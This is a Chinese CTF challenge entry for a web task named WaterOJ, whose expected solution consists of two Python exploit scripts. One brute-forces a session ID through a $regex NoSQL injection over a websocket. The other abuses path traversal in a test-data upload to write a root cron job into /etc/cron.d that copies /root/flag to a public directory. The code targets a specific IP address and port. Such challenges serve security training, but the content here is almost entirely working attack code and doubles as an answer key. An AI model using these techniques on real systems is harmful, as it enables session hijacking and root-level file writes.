* **题目名称：** WaterOJ

* **题目类型：** WEB

* **题目难度：** 简单

* **出题人：** ASTERIAX

* **考点：**

    NoSQL 注入

    路径穿越

* **描述：**

bushi，这给我干哪来了？这还是CTF吗？

* **预期解：**
```py
# sid.py
import json
import sys
from collections import deque

import requests
from websockets.sync.client import connect

URL = "http://8.134.183.193:32779"
WSURL = "ws://8.134.183.193:32779/ws"
HEX = "0123456789abcdef"
LEN = 16

def ask(ws, pattern):
    ws.send(json.dumps({
        "operation": "subscribe",
        "channels": ["inbox"],
        "credential": {"$regex": pattern},
        "request_id": 1}))
    
    reply = json.loads(ws.recv())
    if reply.get("operation") == "verify":
        accept = reply.get("accept") or []
        return int(accept[0].split(":")[1]) if accept else None

with connect(WSURL) as ws:
    if ask(ws, ".*") is None:
        sys.exit("server did not answer the regex probe")

    queue = deque([""])
    while queue:
        prefix = queue.popleft()
        if len(prefix) == LEN:
            r = requests.get(f"{URL}/manage/dashboard?sid={prefix}", allow_redirects=False)
            print(f"[{'+' if r.status_code == 200 else '-'}] {prefix} -> {r.status_code}")
        else:
            queue.extend(prefix + char for char in HEX if ask(ws, f"^{prefix}{char}") is not None)
```

```py
# cron.py
import time
import requests

URL = "http://8.134.183.193:32779"
SID = "ac60298680b6d7cb"
PID = 1001
EXFIL = "/var/lib/wateroj/store/assets"
TRAVERSAL = "../../../../../../../etc/cron.d/ojsync"

name = f"f{int(time.time() * 1000):x}.txt"
job = f"* * * * * root cp /root/flag {EXFIL}/{name} && chmod 644 {EXFIL}/{name}\n"

cookie = {"sid": SID}

r = requests.get(f"{URL}/manage/dashboard?sid={SID}", allow_redirects=False)
print(f"[{'+' if r.status_code == 200 else '-'}] dashboard: {r.status_code}")

r = requests.post(f"{URL}/manage/problem/{PID}/testdata", cookies=cookie,
                  data={"filename": ""}, files={"file": (TRAVERSAL, job, "application/octet-stream")},
                  allow_redirects=False)
print(f"[{'+' if r.status_code == 302 else '-'}] upload: {r.status_code}")

r = requests.post(f"{URL}/p/{PID}/submit", cookies=cookie,
                  data={"lang": "py", "code": "a, b = map(int, input().split())\nprint(a + b)\n"},
                  allow_redirects=False)
print(f"[{'+' if r.status_code == 302 else '-'}] submit: {r.status_code}")

for _ in range(10):
    time.sleep(10)
    r = requests.get(f"{URL}/assets/{name}", allow_redirects=False)
    if r.status_code == 200:
        print(f"[+] {r.text.strip()}")
        break
```

* **flag：** 动态 FLAG。


* **附件：**  `player/wateroj.zip` 

